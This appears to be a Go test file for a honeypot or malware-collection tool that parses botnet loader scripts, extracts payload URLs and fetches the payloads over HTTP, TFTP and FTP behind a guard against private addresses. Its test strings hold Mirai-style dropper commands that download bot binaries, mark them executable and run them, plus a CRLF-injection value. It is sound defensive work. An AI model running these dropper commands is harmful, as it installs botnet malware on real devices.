// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package collecte

import (
	"bufio"
	"bytes"
	"context"
	"encoding/binary"
	"fmt"
	"net"
	"net/netip"
	"os"
	"sort"
	"strings"
	"syscall"
	"testing"
)

// Chargeur réel du 07/12 (gk2), adresse remplacée par 192.0.2.10 (TEST-NET-1).
func TestExtraireChargeurReel(t *testing.T) {
	b, err := os.ReadFile("testdata/loader-masque.sh")
	if err != nil {
		t.Fatal(err)
	}
	if TypeDe(b) != "script" {
		t.Fatal("le chargeur doit être vu comme un script")
	}
	var attendu []string
	for _, n := range []string{"armv5te", "armv6", "armv7-a", "aarch64", "mips", "mipsel", "powerpc", "x86_64", "x86"} {
		for _, s := range []string{"http", "tftp", "ftp"} {
			attendu = append(attendu, s+"://192.0.2.10/bot."+n)
		}
	}
	obtenu := ExtraireRebonds(b)
	sort.Strings(attendu)
	sort.Strings(obtenu)
	if strings.Join(obtenu, "\n") != strings.Join(attendu, "\n") {
		t.Fatalf("cibles :\n%s", strings.Join(obtenu, "\n"))
	}
	// Adresse de documentation : toutes refusées par la garde, aucune connexion.
	appels := 0
	n := Rebondir(context.Background(), b, 0, func(context.Context, Cible) (Resultat, error) { appels++; return Resultat{}, nil }, nil,
		func(tv Tentative) {
			if !tv.Refuse {
				t.Errorf("%s admise", tv.URL)
			}
		})
	if n != 27 || appels != 0 {
		t.Fatalf("tentatives %d, connexions %d", n, appels)
	}
}

func TestExtraireBoucleEtLitterales(t *testing.T) {
	s := "#!/bin/sh\ncd /tmp || cd /var/run\nfor a in arm arm5 \"mips\" mpsl x86; do wget http://1.2.3.4/bins/x.$a -O x; chmod +x x; ./x; done\n" +
		"wget https://exemple.org:8443/y.sh\ncurl -O http://5.6.7.8/z\nN=sora; busybox wget http://9.9.9.9/${N}.arm7\n" +
		"wget http://1.1.1.1/$INCONNUE\n"
	obtenu := ExtraireRebonds([]byte(s))
	attendu := []string{"http://1.2.3.4/bins/x.arm", "http://1.2.3.4/bins/x.arm5", "http://1.2.3.4/bins/x.mips",
		"http://1.2.3.4/bins/x.mpsl", "http://1.2.3.4/bins/x.x86", "https://exemple.org:8443/y.sh", "http://5.6.7.8/z",
		"http://9.9.9.9/sora.arm7"}
	if strings.Join(obtenu, " ") != strings.Join(attendu, " ") {
		t.Fatalf("cibles : %v", obtenu)
	}
}

func TestExtraireTFTPetFTPget(t *testing.T) {
	s := "#!/bin/sh\nH=dl.exemple.net\ntftp $H -c get a1\ntftp -r a2 -g 1.2.3.4\n/bin/busybox tftp -g -l l -r a3 1.2.3.4 2>/dev/null\n" +
		"ftpget -v -u u -p p -P 2121 1.2.3.4 loc a4\nbusybox ftpget 1.2.3.4 a5\n"
	attendu := []string{"tftp://dl.exemple.net/a1", "tftp://1.2.3.4/a2", "tftp://1.2.3.4/a3", "ftp://1.2.3.4:2121/a4", "ftp://1.2.3.4/a5"}
	if o := ExtraireRebonds([]byte(s)); strings.Join(o, " ") != strings.Join(attendu, " ") {
		t.Fatalf("cibles : %v", o)
	}
}

func TestPlafondCibles(t *testing.T) {
	var l []string
	for i := 0; i < 50; i++ {
		l = append(l, fmt.Sprintf("a%d", i))
	}
	s := "#!/bin/sh\nfor b in " + strings.Join(l, " ") + "; do wget http://1.2.3.4/$b; done\nwget http://1.2.3.4/" + strings.Repeat("x", 600) + "\n"
	if n := len(ExtraireRebonds([]byte(s))); n != RebondsMax {
		t.Fatalf("%d cibles, plafond %d", n, RebondsMax)
	}
	if o := ExtraireRebonds([]byte("#!/bin/sh\nwget http://1.2.3.4/" + strings.Repeat("x", 600))); len(o) != 0 {
		t.Fatal("URL trop longue retenue")
	}
}

func TestRebondAdressesPriveesRefusees(t *testing.T) {
	s := "#!/bin/sh\nwget http://10.0.0.1/a\nwget http://127.0.0.1/b\nftpget 192.168.1.1 c c\ntftp -r d -g 169.254.1.1\nwget http://[::1]/e\nwget http://1.1.1.1:25/f\n"
	appels := 0
	n := Rebondir(context.Background(), []byte(s), 0, func(context.Context, Cible) (Resultat, error) { appels++; return Resultat{}, nil }, nil,
		func(tv Tentative) {
			if !tv.Refuse || tv.Err == nil {
				t.Errorf("%s admise", tv.URL)
			}
		})
	if n != 6 || appels != 0 {
		t.Fatalf("tentatives %d, connexions %d", n, appels)
	}
}

// Profondeur 1 : les enfants d'un script de session sont collectés ; un script obtenu au second niveau ne l'est pas.
func TestProfondeurUn(t *testing.T) {
	parent := []byte("#!/bin/sh\nwget http://1.1.1.1/etage2.sh\nwget http://1.1.1.1/bot.mips\n")
	enfant := []byte("#!/bin/sh\nwget http://8.8.8.8/etage3\n")
	var vus []string
	rec := func(_ context.Context, c Cible) (Resultat, error) {
		vus = append(vus, c.URL)
		return Resultat{Code: 200, Contenu: enfant}, nil
	}
	var enfants [][]byte
	if n := Rebondir(context.Background(), parent, 0, rec, nil, func(tv Tentative) { enfants = append(enfants, tv.Res.Contenu) }); n != 2 {
		t.Fatalf("niveau 1 : %d", n)
	}
	for _, e := range enfants {
		if n := Rebondir(context.Background(), e, 1, rec, nil, func(Tentative) { t.Fatal("niveau 2 suivi") }); n != 0 {
			t.Fatal("niveau 2 suivi")
		}
	}
	if len(vus) != 2 {
		t.Fatalf("connexions : %v", vus)
	}
	// Un ELF n'est jamais lu comme un script.
	elf := append([]byte("\x7fELF\x01\x01\x01"), make([]byte, 40)...)
	if Rebondir(context.Background(), append(elf, "http://1.1.1.1/x"...), 0, rec, nil, func(Tentative) {}) != 0 {
		t.Fatal("ELF suivi")
	}
	// garder : une URL tentée récemment est écartée.
	if Rebondir(context.Background(), parent, 0, rec, func(u string) bool { return !strings.HasSuffix(u, ".sh") }, func(Tentative) {}) != 1 {
		t.Fatal("garder ignoré")
	}
}

func TestArchDe(t *testing.T) {
	mips := append([]byte("\x7fELF\x01\x02\x01"), make([]byte, 13)...)
	mips[19] = 8
	if ArchDe(mips) != "mips" || ArchDe([]byte("#!/bin/sh")) != "" {
		t.Fatal("arch")
	}
}

func TestPortsPassifs(t *testing.T) {
	if portPASV("Entering Passive Mode (10,0,0,1,195,80)") != 50000 || portEPSV("Entering Extended Passive Mode (|||40001|)") != 40001 ||
		portPASV("(1,2,3)") != 0 || portEPSV("rien") != 0 {
		t.Fatal("PASV/EPSV")
	}
}

func sansGarde(t *testing.T) {
	avant := controleConnexion
	controleConnexion = func(string, string, syscall.RawConn) error { return nil }
	t.Cleanup(func() { controleConnexion = avant })
}

// Serveur FTP minimal local : connexion anonyme, EPSV refusé, PASV annonçant une AUTRE adresse (ignorée).
func TestFTPLocal(t *testing.T) {
	sansGarde(t)
	charge := bytes.Repeat([]byte("\x7fELF robot factice "), 500)
	l, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer l.Close()
	var cmds []string
	go func() {
		c, err := l.Accept()
		if err != nil {
			return
		}
		defer c.Close()
		r := bufio.NewReader(c)
		fmt.Fprint(c, "220-bienvenue\r\n220 pret\r\n")
		var dl net.Listener
		for {
			ligne, err := r.ReadString('\n')
			if err != nil {
				return
			}
			ligne = strings.TrimSpace(ligne)
			cmds = append(cmds, ligne)
			switch {
			case strings.HasPrefix(ligne, "USER"):
				fmt.Fprint(c, "331 mot de passe\r\n")
			case strings.HasPrefix(ligne, "PASS"):
				fmt.Fprint(c, "230 ok\r\n")
			case ligne == "TYPE I":
				fmt.Fprint(c, "200 binaire\r\n")
			case ligne == "EPSV":
				fmt.Fprint(c, "500 inconnu\r\n")
			case ligne == "PASV":
				dl, _ = net.Listen("tcp4", "127.0.0.1:0")
				p := dl.Addr().(*net.TCPAddr).Port
				fmt.Fprintf(c, "227 Entering Passive Mode (10,9,8,7,%d,%d)\r\n", p>>8, p&255)
			case strings.HasPrefix(ligne, "RETR "):
				d, err := dl.Accept()
				if err != nil {
					return
				}
				fmt.Fprint(c, "150 envoi\r\n")
				d.Write(charge)
				d.Close()
				dl.Close()
				fmt.Fprint(c, "226 fini\r\n")
			case ligne == "QUIT":
				fmt.Fprint(c, "221 au revoir\r\n")
				return
			}
		}
	}()
	port := l.Addr().(*net.TCPAddr).Port
	r, err := ftpRetr(context.Background(), netip.MustParseAddr("127.0.0.1"), port, "bot.mips")
	if err != nil || r.Code != 200 || !bytes.Equal(r.Contenu, charge) {
		t.Fatalf("ftp : %v code %d taille %d", err, r.Code, len(r.Contenu))
	}
	if !contient(cmds, "USER anonymous") || !contient(cmds, "RETR bot.mips") {
		t.Fatalf("commandes : %v", cmds)
	}
	if _, err := ftpRetr(context.Background(), netip.MustParseAddr("127.0.0.1"), port, "a\r\nDELE b"); err == nil {
		t.Fatal("injection CRLF admise")
	}
}

// Serveur TFTP minimal local : deux blocs (512 + reste).
func TestTFTPLocal(t *testing.T) {
	charge := bytes.Repeat([]byte{0xab}, 700)
	pc, err := net.ListenPacket("udp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer pc.Close()
	avant := portTFTP
	portTFTP = pc.LocalAddr().(*net.UDPAddr).Port
	defer func() { portTFTP = avant }()
	go func() {
		b := make([]byte, 600)
		n, client, err := pc.ReadFrom(b)
		if err != nil || n < 4 || binary.BigEndian.Uint16(b[:2]) != 1 || !strings.HasPrefix(string(b[2:n]), "bot.arm\x00octet") {
			return
		}
		for i, bloc := range [][]byte{charge[:512], charge[512:]} {
			pc.WriteTo(append([]byte{0, 3, 0, byte(i + 1)}, bloc...), client)
			pc.ReadFrom(b) // ACK
		}
	}()
	ctx, fin := context.WithTimeout(context.Background(), 5e9)
	defer fin()
	r, err := tftp(ctx, netip.MustParseAddr("127.0.0.1"), "bot.arm")
	if err != nil || r.Code != 200 || !bytes.Equal(r.Contenu, charge) {
		t.Fatalf("tftp : %v code %d taille %d", err, r.Code, len(r.Contenu))
	}
}
